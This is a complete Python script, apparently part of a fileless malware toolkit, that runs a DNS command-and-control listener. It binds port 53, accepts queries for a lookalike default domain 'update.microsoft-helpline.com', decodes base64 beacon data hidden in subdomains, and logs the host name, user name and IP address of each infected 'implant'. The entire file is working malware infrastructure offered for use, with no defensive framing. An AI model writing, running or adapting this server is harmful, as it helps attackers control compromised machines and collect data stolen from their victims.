#!/usr/bin/env python3
"""
File-Less-M@lware DNS C2 Server
Standalone DNS beacon listener.
"""

import socket
import base64
import logging
import argparse

try:
    from dnslib import DNSRecord, RR, A
except ImportError:
    print("[!] dnslib not installed. Run: pip install dnslib")
    raise

logging.basicConfig(level=logging.INFO, format='[%(asctime)s] %(message)s')
log = logging.getLogger('SkynetFC-DNS')


def decode_beacon(subdomain: str, source_ip: str):
    """Decode base64 beacon data from DNS subdomain"""
    try:
        padded = subdomain + '=' * (4 - len(subdomain) % 4)
        decoded = base64.b64decode(padded).decode('utf-8', errors='ignore')
        parts = decoded.split('|')
        if len(parts) >= 2:
            log.info(f"[IMPLANT] HOST={parts[0]} USER={parts[1]} IP={source_ip}")
        else:
            log.info(f"[IMPLANT] DATA={decoded[:80]} IP={source_ip}")
    except Exception:
        log.info(f"[DNS] Raw beacon from {source_ip}: {subdomain[:40]}...")


def run(host: str = '0.0.0.0', port: int = 53, domain: str = 'update.microsoft-helpline.com'):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind((host, port))
    log.info(f"[DNS] Listening on {host}:{port} | Domain: {domain}")

    while True:
        try:
            data, addr = sock.recvfrom(512)
            request = DNSRecord.parse(data)
            qname = str(request.q.qname).rstrip('.')

            if domain in qname:
                subdomain = qname.replace(f'.{domain}', '').split('.')[-1]
                decode_beacon(subdomain, addr[0])

            reply = request.reply()
            sock.sendto(reply.pack(), addr)

        except KeyboardInterrupt:
            log.info("[DNS] Shutting down.")
            break
        except Exception as e:
            log.error(f"[DNS] Error: {e}")


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='File-Less-M@lware DNS Listener')
    parser.add_argument('--host', default='0.0.0.0')
    parser.add_argument('--port', type=int, default=53)
    parser.add_argument('--domain', default='update.microsoft-helpline.com')
    args = parser.parse_args()
    run(args.host, args.port, args.domain)
